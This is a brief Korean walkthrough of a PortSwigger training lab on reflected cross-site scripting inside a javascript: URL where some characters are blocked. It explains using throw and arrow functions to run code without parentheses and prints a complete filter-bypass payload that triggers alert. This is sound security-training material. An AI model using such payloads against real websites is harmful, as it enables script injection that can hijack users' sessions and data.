# 일부 문자가 차단된 JavaScript URL 안의 Reflected XSS

- 원문: [Lab](https://portswigger.net/web-security/cross-site-scripting/contexts/lab-javascript-url-some-characters-blocked)
- 난이도: 🔴 고급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

`javascript:` URL 안, 일부 문자 차단. 제한된 문자로 코드 실행.

## 풀이

throw/arrow 함수 등 괄호·세미콜론 없이 실행하는 알려진 기법을 쓴다.

```
&'},x=x=>{throw/**/onerror=alert,1337},toString=x,window+'',{x:'
```

## 포인트

- 고급 랩. 차단 문자 집합에 맞춘 정교한 페이로드가 필요하니 치트시트/DevTools로 검증.
